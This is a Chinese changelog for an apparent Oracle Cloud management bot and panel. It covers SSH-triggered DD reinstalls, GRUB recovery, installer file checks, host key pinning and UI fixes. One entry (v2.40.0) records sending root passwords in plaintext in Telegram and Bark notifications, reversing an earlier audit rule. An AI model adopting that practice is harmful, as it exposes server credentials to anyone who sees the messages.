- **不动的部分**：不开 DD 的正常开机流程不动（创建、抢机、通知、IPv6 均不受影响）；IPv6 分配竞态 bug（创建后 2 秒分 IPv6、主网卡未挂上就失败且不重试）是另一个问题，本版不动；ddtest3 已诊断完（DD 实际成功，SSH 不通是 IPv6 问题），30 轮 IPv6 测试跑完就删实例连盘一起清掉。

## [2.42.1] - 2026-12-07

本版是修订版（修订号 +1）：DD 安装器文件校验改成真实校验、P0 前提修正、触发侧上传校验。

- **复现结论（2026-12-07 真机复现，报告见 ~/workspace/dd-repro/REPORT.md）**：v2.42.0 在下载完好的情况下一次成功——同规格机（圣何塞 ARM 3 核/12GB）上当前 staging 的 `build_dd_script` 跑完约 3 分钟 Debian 13 在 16789 上起来，SSH 通。g35 / web-g36 的 30 分钟黑屏在当前版代码上没有重现。**web-g36 黑屏最可信的解释**：那次 InstallNET 下载坏了（网络抖动），P1 的同源 cmp 没拦住（坏下载两边一起坏、一起通过），装了坏的安装器文件导致黑屏；g35 跑的则是 v2.41.1 旧脚本（无 P0/P1），安装器被钉成持久默认、失败后反复进坏启动项。
- **P1 安装器文件真实校验（`oci/dd_init.py` 的 `build_dd_script`）**：只看“存在且非空”+ 同源 cmp 不够，下载本身坏了检不出来。现在另加文件头 magic 与大小下限校验：`/boot/vmlinuz` 须是 Linux kernel ARM64（Image 头偏移 56 处 magic `"ARMd"`，原始或 gzip 包裹均认）且大于 10MiB（实测内核 30–37MB）；`/boot/initrd.img` 须是 gzip（头两字节 `1f 8b`）且 `gzip -t` 完整（拦截断）且大于 10MiB（实测 initrd 42–43MB）。原有的存在/非空/cmp 仍保留作附加检查。`grub.cfg` 校验在 grep 菜单项之外再加语法校验：系统有 `grub-script-check` 就跑它，不通过即判失败；没有该命令的系统跳过（不阻断）。不合格仍走原有失败路径（写 `/root/mbot-dd-failed` 标记、清一次性启动项、`sleep 5; reboot` 回原系统），失败原因现在写具体是哪一项不合格（magic/大小/截断/不一致/语法），不再只有笼统的“missing, empty or mismatched”。校验只用 od/gzip/stat/cmp 等通用工具，跨发行版，不硬编码只适用于 Debian 的路径。
- **P0 前提修正（同上，不改运行时行为）**：v2.42.0 的注释称 InstallNET“改 GRUB_DEFAULT + grub2-set-default + 一次性 grub2-reboot”是错的——2026-12-07 审计（报告见 ~/workspace/dd-p0p1-audit.md）核实上游 InstallNET 后确认：Ubuntu 实际走 Debian `isGrub1` 分支，只把安装器菜单项插到 grub.cfg 第 0 项，不改 `/etc/default/grub`、不调 `grub-set-default`、不调 `grub-reboot`；安装器能启动只因菜单项是第 0 项且烘焙默认本来就是 0。实测状态下 P0 恢复是无操作（GRUB_DEFAULT 0→0，grub.cfg 只多一个前导空格）；P0 只在 RedHat 式路径（InstallNET 真改了数字默认项）下才有事可做，在此保留作无害的安全网。注释（Python 注释与生成脚本内的注释）已改成实测相符的描述；日志里“(one-time installer boot kept)”的误导文案已去掉（只改文案，不改逻辑）；`tests/test_dd_init.py` 里按错误模型断言的用例（“恢复必须保留一次性启动”）已按修正后的模型重写。
- **Trigger 上传校验（同上，`trigger_dd_via_ssh`）**：上传后校验——SFTP `stat` 比大小、远端 `sha256sum` 比内容，不一致即返回触发失败，不启动可能截断/损坏的脚本（旧版只靠 Paramiko `close()` 抛错，静默损坏发现不了）。启动确认防陈旧日志误报：启动前先删旧 `/root/mbot-dd.log`（上一轮残留会让 `test -f` 确认误报已启动），确认只认本次运行新建的日志。只改触发侧，DD 命令本身（-debian 13、端口、密码、swap）与 30 分钟超时口径不动。
- **测试补齐**：`tests/test_dd_init.py` 新增 `TestDdReliabilityV2421`（16 个测试）：P1 的 magic/大小校验从生成的脚本里抽出函数、在假根目录实跑（有效内核/initrd 通过、坏 magic/过小/非 gzip/截断 gzip/`cmp` 分叉均失败并报具体原因，gzip 包裹的内核也通过）；grub.cfg 语法校验接线实跑（假 `grub-script-check` 通过/失败/不存在三种情形）；触发侧上传大小不一致、SHA256 不一致均返回失败且不启动、正常上传先校验后启动、启动前删旧日志。相关测试（`tests/test_dd_init.py` 90 个、`tests/test_v200_web.py` 53 个，含随升版更新的版本断言）0 失败；全量 4961 个测试、4 个失败、1 个跳过，4 个失败均为基线已有（脱敏扫描 2 个、`/instances` 渲染含保留 IP 1 个、创建接口 `target_cpu` 断言 1 个，均已逐一核实与本次改动无关——其中 `target_cpu` 一项在换回 .160 的 v2.42.0 原版 `dd_init.py` 后仍同样失败）。
- **不动的部分**：v2.41.1 的通知逻辑（host key 按 IP+端口钉、CPU 筛选 gate）不动；DD 命令本身与 30 分钟超时口径不动；不重发旧通知。

## [2.42.0] - 2026-12-07

本版是功能版（次版本 +1）：DD 可靠性修复——DD 失败后可恢复、进度可见、安装器文件校验失败快速报错。

- **根因（2026-12-07 web-g35 实测）**：DD 触发是成功的，死在触发之后。InstallNET 改完 GRUB 并重启后，实例卡在 netboot 安装器内核起不来的阶段；且 InstallNET 把安装器菜单项同时设成了持久默认启动项（改 /etc/default/grub 的 GRUB_DEFAULT + grub2-set-default），所以 SOFTRESET/重启只会反复进同一个起不来的启动项，实例一直全黑、救不回来。证据：同流程的 web-g34 触发后 4 分 42 秒就连上了 16789 的新 Debian；web-g35 触发成功但 23+11 分钟无任何进展、没有任何 :16789 的 host key 记录；上游 InstallNET.sh SHA256 与代码钉死值一致；user-data 与 SSH 两种触发方式同死法，说明故障在触发下游。另：DD 脚本日志锁死在黑掉的实例里，面板侧没有任何副本，触发之后实例内部发生了什么是黑盒。
- **P0 GRUB 持久默认恢复（`oci/dd_init.py` 的 `build_dd_script`）**：DD 脚本在 InstallNET 跑之前先记下原默认启动项（/etc/default/grub 的 GRUB_DEFAULT + grubenv 的 saved_entry），跑完后恢复回原来的 Ubuntu 入口，分三层：saved_entry（grub2-set-default，grub-set-default 兜底）、/etc/default/grub 的 GRUB_DEFAULT、grub.cfg 里已烘焙的数字默认项（只碰数字行，${next_entry} 的一次性启动行不动）。只保留 InstallNET 设的一次性 grub2-reboot：首次重启仍进安装器；安装器失败时下次重启自动回原系统，而不是反复进坏安装器。恢复任一步失败都不阻断 reboot。跨发行版：grub2-* 与 grub-* 双命令名都试，grub.cfg 按 /boot/grub/grub.cfg 与 /boot/grub2/grub.cfg 都找。DD 命令本身（-debian 13、端口、密码、swap）与 30 分钟 DD 超时口径不动。
- **P1 DD 脚本进度上报（同上）**：mbot-dd.sh 在每个关键步骤后写带时间戳的进度行（curl 完成、SHA 通过、InstallNET 退出码、GRUB 改写完成、即将 reboot），落到 /root/mbot-dd.log；触发侧（trigger_dd_via_ssh）在启动脚本后、实例重启前读回已产生的进度行（最多等 30 秒），拼进触发成功的任务日志，下次再黑立刻知道死在哪一步。
- **P1 安装器文件校验（同上）**：bash InstallNET.sh 跑完后、reboot 之前，校验 /boot/vmlinuz 与 /boot/initrd.img 存在且非空、且与 /tmp 下载件内容一致（cmp），同时校验 grub.cfg 里有安装器菜单项；不合格不进安装器，写 /root/mbot-dd-failed 标记、清掉一次性启动项（unset next_entry），直接 reboot 回原 Ubuntu。watcher（wait_for_dd）在 22 端口连上旧系统时读到标记即发 dd_trigger_failed（复用已有事件，机器人端与网页端已按失败双通道通知），不再等 30 分钟超时。触发前与脚本开头都先清掉上次失败残留的标记，watcher 只认本次运行写的标记。
- **测试补齐**：`tests/test_dd_init.py` 新增 `TestDdReliabilityV2420`（GRUB 默认事前记录与三层恢复、一次性启动保留、进度行、文件校验缺失时不进安装器、触发读进度、watcher 读标记快速失败）；`test_dd_script_reboots_unconditionally` 按新脚本结构更新（reboot 不再紧跟 InstallNET 命令同一行，成功与失败路径各有 sleep 5; reboot）。另用桩命令在假根目录里实跑生成的 DD 脚本验证：正常场景 GRUB 默认恢复、一次性启动保留、进安装器；内核截断场景写 DD_FAILED 标记、清 next_entry、重启回原系统。
- **遗留**：DD 等待跨部署持久化未做——部署重启仍会杀掉正在等的 DD watcher（daemon 线程随 web 进程死亡）。要持久化需把 DD 参数（IP、密码、初始化脚本、公钥、文件、通知信息）写进任务记录并在 web/bot 启动时恢复，改动较大、风险高，本版先不做；部署前须确认无正在等的 DD 任务。

## [2.41.1] - 2026-12-07

本版是修订版（修订号 +1）：修 v2.41.0 SSH 触发 DD 的 host key 误报，导致 DD 完成通知与初始化脚本全丢。

- **根因**：`wait_for_dd` 每轮按（目标端口 → 22）顺序试连，共用一个只按 IP 钉住 host key 的表。v2.41.0 改成 SSH 触发后，watcher 在触发刚返回时就启动，此时 Ubuntu 还在 22 上（InstallNET 还在下载/准备，没重启），watcher 先连上 22 钉住了旧系统指纹；Debian 装好上到目标端口（默认 16789）时指纹是新生成的，与钉住的旧指纹一比就误判“可能中间人攻击”，停掉 DD 等待。实例本身 DD 是成功的（Debian 13.8 已起来），但 M_Bot 没发 DD 完成通知、没跑初始化脚本、没补公钥。2026-12-07 17:45:59 创建的圣何塞 ARM_2026-12-07（新实例，IP 203.0.113.x）就是这么丢的：任务日志 03:49:14 钉住 TOFU、03:53:56 指纹变化停等待；开机成功通知当时已正常发出（Telegram 与 Bark 均已发送），缺的是 DD 完成那条。
- **修法（`oci/dd_init.py`）**：host key 钉住表改按 (IP, 端口) 钉住——同一 IP 的不同端口是不同端点，分开钉；22（旧系统）与 DD 端口（新系统）指纹不同是重装的正常结果，不再误报；同一端点指纹变了仍立即停轮询并告警（防中间人逻辑不动）。`_pinned_fp`（DD 完成通知里的指纹）优先取 DD 目标端口那把，回落 22。
- **失败通知补齐（`web/tasks.py` 与 `tgbot/handlers_extra.py` 同步）**：两边 `_on_event` 的失败分支都加上 `dd_host_key_changed`，host key 变化停等待时也双通道推“❌ DD 初始化失败”（之前只记任务日志，用户收不到提醒）。
- **开机通知延迟修复（`tgbot/cpu_policy.py`、`web/tasks.py`、`tgbot/handlers_extra.py` 同步）**：7J13 CPU 筛选只对 E2 形状生效。表单默认“只抢 7J13”，A1 ARM 开机也跑这道检查：等公网 IP 60 秒 + SSH 轮询 10 次 × 15 秒，白等约 3 分钟才发开机通知（2026-12-07 圣何塞两台 ARM_2026-12-07 web-g34、web-g35 各多等 193 秒，用户反馈“有点晚”）；SSH 一旦通了还会把刚抢到的好机器当“CPU 不符”释放掉。gate 后 A1 抢到即通知，任务日志写明“目标 CPU 筛选只对 E2 形状生效……抢到即留”。E2 抢机不受影响（仍筛 7J13，默认补全与 any 选项不动）。
- **测试补齐**：`tests/test_dd_init.py` 新增 `TestWaitForDdPortScopedPinning`（复现 web-g34：先连 22 再连目标端口必须完成；同一端点指纹变了仍必须停）；`tests/test_v240_boot_notice.py` 新增机器人端与网页端 `dd_host_key_changed` 回调都推失败通知的测试；`tests/test_audit_v2312_group_d.py` 的 store 种子键改成 (IP, 端口)。

## [2.41.0] - 2026-12-07

本版是功能版（次版本 +1）：新机 DD 从 cloud-init user-data 触发改成 SSH 触发。

- **背景**：2026-12-07 用户用网页版创建圣何塞 ARM_2026-12-07（A1.Flex 3 核 12GB），勾了 DD，结果 DD 失败：30 多分钟机器完全没反应（ping/22/16789/串口全不通），SOFTRESET 也救不回来。已核实 user-data 确实挂上了（OCI 元数据 476 字节就是 DD 脚本）、脚本本身没错（bash 语法过、InstallNET.sh SHA256 对得上、参数都对、ARM 自动识别）。结论是 cloud-init 在首启过程中跑 DD 脚本这个触发方式不可靠；用户手动 DD（先 SSH 进已启动好的 Ubuntu 再跑 InstallNET）一直是好的。DD 命令本身不变，只改触发方式。
- **新流程**：user-data 不再放 DD 脚本，改放正常 cloud-config（root 密码 + ssh_pwauth + PermitRootLogin），实例先正常启动到 Ubuntu，SSH 22 可用；抢机成功后 M_Bot 先等 SSH 22 通，再 SSH 进去把 DD 脚本传上去后台跑（脚本自己 reboot 进安装器）；之后沿用现有 DD watcher 等 Debian 在新端口（默认 16789）起来、跑初始化脚本、发通知。
- **SSH 触发（`oci/dd_init.py` 新增 `trigger_dd_via_ssh`）**：等 SSH 22（Ubuntu）能用 root+密码登录，轮询超时 10 分钟（每 15 秒试一次），用 TOFU 钉住 host key（独立 store，DD 后指纹会变，watcher 另有自己的 store）；把 `build_dd_script` 生成的 DD 脚本经 SFTP 传到 `/root/mbot-dd.sh`（0700），以 `setsid nohup bash /root/mbot-dd.sh >/root/mbot-dd.log 2>&1 </dev/null &` 后台跑，SSH 不阻塞、断开不打断；启动后同一会话确认一次进程/日志文件已存在，确认失败返回 False；不等 DD 完成（watcher 负责）。`start_dd_trigger_and_init` 在 daemon 线程里先触发、成功后在同一线程调现有 `run_dd_init`（等 Debian 13 + 跑初始化脚本），失败发 `dd_trigger_failed` 事件。
- **调用方同步（机器人端与网页版）**：`web/tasks.py` 与 `tgbot/handlers_extra.py` 的 DD 分支改成“先 SSH 触发、再起 watcher”；失败分支加上 `dd_trigger_failed`，走现有 `notify_dual` 发“DD 触发失败”通知（与 dd_timeout / init_timeout / init_failed 同一分支样式）。DD 前先放行新端口、DD 完成清旧端口（old_port=22）的逻辑不动；v2.40.0 的 `notify_dd_done` / `notify_dual` 调用一律不动。
- **user-data 改动（`tgbot/boot_form.py` 的 `build_user_data`）**：dd=True 时不再返回 DD 脚本，改为返回纯密码 cloud-config（与现有“只有 root 密码”分支同样内容）；dd=True 时忽略 startup_script（用户初始化脚本仍走 DD 后的 run_dd_init，不在 DD 前的 Ubuntu 上跑）；无 root 密码时仍抛 ValueError。`web/routes/create.py` 调 `build_user_data` 传 dd=True 处调用本身不变，注释已改。
- **不动的部分**：已开机实例的重装流程、notify.py 与任何通知逻辑、DD 超时口径（`DD_WAIT_TIMEOUT_SECONDS = 30*60` 不动）、`run_dd_init` / `start_dd_init` / `wait_for_dd` 的等待与初始化逻辑一律不动。
- **测试补齐**：`tests/test_dd_init.py` 新增触发测试（等 22、SFTP 上传、nohup 后台跑、确认、超时/指纹变化/SFTP 失败/取消路径）与包装测试（触发成功进 watcher、触发失败发事件不进 watcher），DD 的 `build_user_data` 测试改成断言返回密码 cloud-config；`tests/test_v239_ssh_port.py`、`tests/test_v240_boot_notice.py`、`tests/test_web_api.py` 的 DD 调用点改 patch 新包装函数，Grabber 拿到的 user-data 断言改成密码 cloud-config。

## [2.40.0] - 2026-12-07

本版是功能版（次版本 +1）：开机成功通知里带 root 密码、SSH 端口与 DD 状态。

- **开机成功通知含 root 密码与 SSH 端口**：开机成功通知（Telegram + Bark 双通道）里直接带 root 密码明文和 SSH 端口号，收到通知就能直接登录，不用再去凭据库翻密码；端口是 DD 开时表单选的端口、DD 关时是 22。密码同时仍存进凭据库，一键 SSH 与 DD 登录照常用。此举推翻 2026-11-29 审计 S2“通知绝不含密码明文”的旧规则，是用户 2026-12-07 明确要求的；通知只发给白名单用户（Telegram 私聊 + 加密 Bark），不要转发给别人。
- **通知里加 DD 状态**：选了 DD 重装的，通知写“正在 DD，完成后会再通知”（DD 进行中，DD 完成与初始化完成会另外通知）；没选 DD 的，通知写“可以正常登录了”。
- **通知正文中英双语**：通知按收通知用户的语言渲染（机器人端按用户语言偏好，网页端按收通知 Telegram 用户存的语言偏好），文案走 tgbot/i18n.py 的 notify.boot_* 键；机器人与网页版同步。
- **DD 完成通知也含 root 密码与 SSH 端口**：DD 完成通知以前就有（机器人端与网页端 dd_done 分支调 notify_dual 发“🔄 DD 完成”），本轮只把正文换成含密码/端口的 notify_dd_done（notify.dd_done_* 文案，中英双语）：实例名/IP、DD 已完成、可以正常登录了，附 root 密码明文和 SSH 端口号（与开机通知同一口径，DD 完成后直接登录）；有初始化脚本时多一行“初始化脚本开始执行，完成后会再通知”，之后还有一条初始化完成通知。

## [2.39.0] - 2026-12-07

本版是功能版（次版本 +1）：公开版 SSH 默认端口改为 16789，舰队真实端口不再出现在公开仓库。

- **公开版 SSH 默认端口改为 16789**：公开仓库里的默认 SSH 端口改为 16789，历史更新记录也按“端口一直是 16789”脱敏；已部署的实例不受影响，端口只在新建/重装时按新默认写入。
- **SSH 端口全部自动识别**：连机时按“实例记录里存的端口 → 16789 → 22”顺序试探，任一端口通即连上；本机脚本用 `detect_ssh_port` 读实际监听端口，不再写死端口。
- **连机先试实例记录里存的端口**：面板一键直连、缩容后开机验证先试实例记录里存的 SSH 端口，再试默认端口与 22；记了端口的老实例（如记了非默认端口的）直连不再失败。救援 SFTP 目标机的端口可用环境变量 `MBOT_SFTP_PORT` 配置（未配置时用默认端口）。
- **开机与 DD 表单加 SSH 端口选项**：开机表单与 DD 重装表单新增 SSH 端口输入，默认 16789，不填即默认；DD 默认用开机时选的端口。
- **端口变了，UFW / fail2ban / 看门狗 / 安全守护自动跟着变**：改端口后防火墙规则、fail2ban jail、流量看门狗与安全守护的 SSH 端口配置自动同步，不用手动改；安全守护每 10 分钟同步一次。
- **OCI 防火墙自动放行新端口**：改端口后自动在子网安全列表/NSG 里放行新端口；已有全放通规则时跳过；旧端口规则清理，只留当前端口。
- **SSH 公钥三种填法，留空即不用**：开机与 DD 表单的 SSH 公钥栏支持粘贴公钥内容（严格校验格式）、自动生成一对密钥并下载（私钥只显示/下载一次，服务端不保存）、上传 .pub 文件，三种任选其一；都不填就是不设公钥，走 root 密码登录，不默认生成、不默认填；面板不再自动返回 keys 路径；公钥只显示类型与末 4 位。
- **换 IP 可以刷段**：换 IP 加段前缀与最大重试次数（默认 10，1–50 次），反复换 IP、每次检查新地址是否落在目标段里，命中即停、不命中继续换，直到用完次数；循环中每次只保留一个保留 IP（删旧建新），不堆积；每次换 IP 有短暂断网，界面上提示；面板与机器人两边同步。
- **目标段自动读取，不用手动输**：Oracle 官方公开清单（无需登录、无需 OCI 凭据），面板拉取一次缓存到数据目录、每周刷新；按实例所在区域动态过滤 tags 含 OCI 的 IPv4 段（57 个区域全支持，新开区下次刷新自动识别，不用改代码）；面板下拉选择、机器人快捷按钮，仍保留手动输入框（想填更细的段时用）；拉取失败回落到缓存，缓存也没有时回落到手动输入，不堵住换 IP。

## [2.38.1] - 2026-12-07

本版是修 Bug 版（修订号 +1）：修救机页缩容教程点开报 HTTP 403。

- **根因**：教程引用的两条 OCI 报错原文里有逐字短语 “must be greater than or equal to”，正好是 Coraza CRS `php-errors.data` 第 2046 行，规则 953100（PHP 信息泄露，severity error = 异常分 4）在响应体里命中，出站阈值是 4，959100 直接拦截——浏览器点开教程得 403，而直连 127.0.0.1:9527 的 curl 是 200（不走 nginx/Coraza）。面板应用本身没问题，文件也在、权限也对。
- **修法**：两版教程片段里引用的两条 OCI 报错改用 “≥” 简写（`must be ≥ …` / `should be ≥ 50GB`），含义不变，触发短语不再出现；教程源文档 TUTORIAL_CN.md / TUTORIAL_EN.md 同步改。未动鉴权、未把教程改成公开路径，仍走登录后的面板内访问。
- **测试补齐**：tests/test_shrink_tutorial.py 新增回归测试，片段里一旦出现 “greater than or equal to” 就失败，防止短语以后被改回来。

## [2.38.0] - 2026-12-07

本版是功能版（次版本 +1）：救机页新增启动盘缩容教程。

- **救机页新增缩容教程（中英两版）**：救机页在 Netboot 救机向导后面新增“启动盘缩容教程（50GB → 47GB，实测）”卡片，与救机其他卡片放在一起。点“查看教程”展开全文，再点收起；教程跟随面板语言切换（中文/英文/跟随浏览器），切换语言时自动重载对应版本。
- **教程内容**：2026-12-06 第 6 次重试实测全记录，17 节加附录：结论、缩容原理、四项额度检查、前置条件、建备份、建 47GB 新盘（四条死路和一条活路）、预缩文件系统到 44G（最关键的一步）、面板三步操作、五步全程与实测耗时（dd 37 分 30 秒）、验证、清理、费用小结、测试中修掉的 bug、已知待改点、常见问题、命令速查附录。
- **内容已打码**：全文无任何真实域名、IP、OCID、租户 ID、邮箱、实例名，一律用占位符；静态片段与测试均做泄漏扫描。
- **实现方式**：教程 Markdown 转成 HTML 静态片段（`web/static/docs/shrink-tutorial-zh.html` / `shrink-tutorial-en.html`），`rescue.js` 按当前语言 fetch 加载；卡片文案走 `i18n.js` 的 `rescue.shrink_*` 键；表格沿用面板 `table.data` 样式，手机上横向滚动。
- **测试补齐**：新增 tests/test_shrink_tutorial.py（7 个）：两版片段齐全（18 个 h2 小节）、无真实值泄漏、表格样式、救机页卡片接线、i18n 中英键齐全、rescue.js 按语言加载与语言切换重载。

## [2.37.3] - 2026-12-06

本版是功能版（次版本 +1）：菜单新增“本月消费”，机器人端与网页版同步。

- **“本月消费”菜单（47 号）**：/oracle 菜单新增“47. 本月消费”，1-34 号不重排。点开一次查全部已配置账号的本月至今费用：账号名、本月费用、币种、预算 SGD 1.00、是否超预算、各订阅区域；费用为 0 也正常显示，不是失败；单账号查失败时该账号单独标“查询失败”，不影响其他账号；最后附全部账号合计（按币种分别合计）。数据来源与每日账单预警同源：tgbot/billing.py 的 `fetch_mtd_cost`（用量 API，MONTHLY 粒度）+ `list_subscribed_regions`，只读调用；注意这里不走 `check_account_billing`，那会停付费实例。
- **网页版同步**：导航栏“配额”后面新增“本月消费”菜单，点开是独立页面（/monthly-cost），同款按账号费用表 + 合计 + 刷新按钮；后端新增 `GET /api/monthly-cost`（30 秒服务端缓存，refresh=1 强制刷新），走面板已有的 OCI 连接，不新建账号、不改权限。
- **中英文同步**：菜单名中文“本月消费”/英文“This Month's Cost”，机器人端 `tgbot/i18n.py` 与网页端 `web/static/js/i18n.js` 的文案同步加。
- **测试补齐**：新增 tests/test_monthly_cost.py（12 个）：多 item 累加、币种空白回退 SGD、超预算判断、费用为 0 正常显示、单账号失败不影响其他账号、订阅区域、中英文文案、47 号菜单接线、Web 接口与页面；tests/test_phase5_tgbot.py 与 tests/test_tgbot_boot_backup_instance.py 的菜单总数断言 45→46。

## [2.37.2] - 2026-12-06

本版是纯修补版（修订号 +1，无新功能）：DD 命令与最后的 reboot 连成一条命令。

- **DD 命令与 reboot 连成一条命令（根因：DD 卡住就是没重启成功）**：圣何塞 3 核测试机 ARM_2026-12-06 的 DD 在 14:26 开始后一直卡住、再无日志，面板从未探测到系统版本；InstallNET.sh 上游结尾只打印让手动输 reboot 就 exit 1，不会自动重启。`oci/dd_init.py` 的 `build_dd_script()` 生成的最后一行现在是 `bash InstallNET.sh -debian 13 -port "16789" -pwd ... -swap "1024"; sleep 5; reboot`——DD 命令和最后的 reboot 用分号连成一条命令。必须用 `;` 不能用 `&&`：InstallNET.sh 正常走完也 exit 1，用 `&&` 链永远跑不到 reboot。SHA256 校验失败分支仍是单独的 `sleep 5; reboot; exit 1`，不受影响。
- **测试同步**：tests/test_dd_init.py 的 test_dd_script_reboots_unconditionally 改成断言同一行含 `; sleep 5; reboot` 且不含 `&& reboot`。

## [2.37.1] - 2026-12-06

本版是纯修补版（修订号 +1，无新功能）：修 v2.37.0 面板实测暴露的两个 bug。

- **SFTP 按钮点不通（根因：前端把 body 编码了两次）**：rescue.js 里四个 `MBot.api` 调用（SFTP 启动、安全恢复、串行控制台、删孤儿盘）都先 `JSON.stringify(body)`，而 `MBot.api`（app.js）里又 `JSON.stringify` 一次，服务端收到的 body 是 JSON 字符串而不是对象，Pydantic 在 handler 执行前就以 422 拒收（“Input should be a valid dictionary or object to extract fields from”）。修三层：rescue.js 四处改传原始对象；app.js 的 `api()` 收到字符串 body 时原样发送，不再重复编码；后端 `POST /api/rescue/sftp-start` 改手动解析 body，双重编码的 JSON 字符串再解一层、空体当 `{}`，真正不是对象的 body 仍报 422。顺手扫到同类问题：gfw.js（监控开关、保存密钥）与 instances.js（看门狗开关）也在 `MBot.api` 里预先 `JSON.stringify`，一并改传原始对象。
- **圣何塞建机失败（根因：可用域没带租户前缀）**：面板实测提交的可用域是裸的 `US-SANJOSE-1-AD-1`，而 OCI 的可用域名必须是 `<前缀>:<区域>-AD-<N>` 形式，圣何塞租户唯一合法值是 `amiO:US-SANJOSE-1-AD-1`（OCI `iam availability-domain list` 实测确认）。镜像、子网、SSH 公钥、额度全部核实无问题，OCI 原始错误是 `launch_instance` 的 `CannotParseRequest`（“Incorrectly formatted request.”，opc-request-id `9B5F0DC2…/…/CA319975…`）。以前 `_ad_region` 对不带冒号的可用域返回 None，一致性校验直接放行，裸可用域一路进任务才失败。修：`_ad_region`（网页端）与 `region_of_availability_domain`（机器人端）都能解析裸可用域；网页创建提交前按 region plan 把裸可用域补全成完整可用域，补不上在提交前就报 400；机器人端校验里裸可用域直接报错。任务日志与失败通知现在会带上 OCI 错误码（如 `OCI 错误码：CannotParseRequest`），下次失败面板上就能看到根因，不用再翻服务端 journal。
- **测试补齐**：新增 tests/test_v2371_panel_fixes.py（19 个）。

## [2.37.0] - 2026-12-06

本版是功能版（次版本 +1）：救机清单四件——SFTP 一键下载启动文件、api_user 防火墙权限、镜像按区域修复、死 TFTP 节点下线。

- **SFTP 下载按钮**：救机页串口救机旁边新增“一键启动 SFTP 下载启动文件”。点一下从 GitHub Release netboot-efi-v1 拉 AMD（netboot.xyz.efi）与 ARM（netboot.xyz-arm64.efi）两个启动文件到 .121 的 /root/sftp-rescue，SHA256 复核，已存在且一致时跳过重传；自动识别架构（ARM 用 arm64、AMD 用 .efi）；自动识别防火墙：系统层（UFW/firewalld/iptables/nftables）与 OCI 层（子网安全列表/NSG，按实例所在子网/VNIC）都要查，缺规则时只开 16789/tcp，权限不够时明确报错不静默跳过；成功后显示连接信息并把 SFTP 地址复制到剪贴板。机器人端同步加了同一入口。关闭 SFTP 按钮这次不做，留待以后加。
- **api_user 加防火墙权限**：创建 M_Bot API 用户的流程（oci/iam.py）显式加上 `manage security-lists` 与 `manage network-security-groups` 两条语句（现有 `manage virtual-network-family` 技术上已含，但用户要求明着写）；三个租户的 api_user 策略随部署后、下次在面板创建/补齐时生效（新建直接 5 条，已存在走 update 合并补齐）。
- **镜像按区域修复**：新建 oci/images.py，建机时按所选区域走面板自己的 OCI 连接拉该区域镜像、用对应 OCID，不再只用一套新加坡镜像；圣何塞建 3c18g ARM 时“镜像区域不匹配”的报错不再出现（已用 mock 流程验到镜像校验通过，未实际建机）。机器人端同步改。
- **F-1 死 TFTP 节点下线**：默认 TFTP 节点清空（默认的公共新加坡节点与 netboot.xyz 演示节点均已死，2026-12-06 实测 15 个公共节点全部超时）；无可用节点时向导明确显示暂不可用并指引到 SFTP/安全恢复；EFI 命令补上 tftp 下载与执行 .efi 两条（按架构二选一）。
- **测试补齐**：新增 tests/test_v237_sftp_rescue.py（26 个）、tests/test_v237_image_region.py（22 个）、tests/test_v237_tftp_nodes.py（15 个）；tests/test_mbot_iam_features.py 同步更新。

## [2.36.0] - 2026-12-06

本版是功能版（次版本 +1）：面板 CSS 全面自适应屏幕尺寸（响应式重构）。

- **统一断点**：1200 / 900 / 640 / 480 四档；原 560px 档并进 640px，不再单独存在；≤1200px 宽屏收紧（侧边栏与内容区收窄），≤900px 侧边栏收进抽屉（已有），≤640px 手机档，≤480px 小屏手机最紧凑档。
- **流式布局**：顶栏字号/间距、logo、页头标题、正文与内容区内边距用 `clamp()` 流式缩放；版本号、图标、退出按钮在任何宽度都不隐藏。
- **资源栏不再藏东西**：仪表盘 + 刷新 + 用户名用 `flex-wrap` 自动换行，窄屏换到第二行，不横向滚动、不藏网速（2.35.3 藏网速的做法已撤销）。
- **网格自动增减列数**：实例/创建/预设/主机四组网格全改 `auto-fit` + `minmax`（`min(…, 100%)` 防超宽），列数随宽度自动增减；≤900px 创建表单仍一列，≤480px 实例操作按钮改两列。
- **表格横向滚动**：数据表在窄屏定最小宽、由 `.table-wrap` 横向滚动，不把页面撑宽。
- **表单/弹窗全宽堆叠**：≤640px 提交按钮满宽、弹窗满宽、弹窗底部按钮换行，输入框不溢出。
- **测试补齐**：`tests/test_v200_web.py` 新增 `TestResponsiveBreakpoints2360`（断点集合、关键元素不隐藏、网格 auto-fit、clamp 流式、资源栏换行、480px 档）；`test_mobile_topbar_and_resourcebar_fit` 改断言 640px 档；`test_v214_menu_iam_ui.py` 的窄屏断言同步改 640px。

## [2.35.4] - 2026-12-06

本版是纯修补版（修订号 +1，无新功能）：手机端顶栏版本号留着。

- **手机端顶栏版本号留着**：用户要求版本号不要在窄屏隐藏（2.35.3 里 560px 以下藏掉了），本版改回显示；为给版本号腾地方，560px 以下时顶栏间距收紧（8px→4px）、图标按钮收小（34px→30px）、logo 收小（30px→26px）、退出按钮收小，汉堡 + logo + 版本号 + 图标 + 退出都放得下。
- **测试补齐**：`test_mobile_topbar_and_resourcebar_fit` 改断言版本号不在窄屏隐藏，并断言收紧顶栏的各条规则。

## [2.35.3] - 2026-12-06

本版是纯修补版（修订号 +1，无新功能）：全局刷新按钮固定在用户名前面 + 手机端菜单栏修复。

- **全局刷新按钮**：资源栏右上角新增“↻ 刷新”按钮，固定在用户名（admin）前面，全站每个页面都有，点一下重载当前页（`window.location.reload()`）。
- **手机端顶栏不再被挤出屏幕**：560px 以下时语言/主题两个下拉由 `app.js`（`placeTopbarSelects`）移进设置齿轮菜单（点齿轮展开就能改，宽屏时移回顶栏），版本号隐藏，汉堡 + logo + 图标 + 退出都放得下；之前两个下拉在窄屏上被挤成只剩上下箭头的小框，设置齿轮和退出按钮直接被顶出屏幕。
- **手机端资源栏不再横向滚动**：560px 以下时网速文字隐藏（CPU/内存/硬盘仪表盘保留）、仪表盘间距收紧、全局刷新按钮收小（30px 高）、用户名保留，右端不再被藏进横向滚动里。
- **手机端页头刷新按钮不再被挤出**：560px 以下时账号/区域下拉限宽 150px，刷新按钮不被挤出右边缘。
- **测试补齐**：`tests/test_v200_web.py` 新增 `TestGlobalRefreshAndMobileTopbar`（刷新按钮位置与重载接线、字典键、设置菜单插槽、560px 菜单栏规则）。

## [2.35.2] - 2026-12-06

本版是纯修补版（修订号 +1，无新功能）：缩容第 ④ 步换盘回读校验 + 第 ⑤ 步 SSH 端口探测（第 5 次缩容重试实测发现的两个真 bug）。

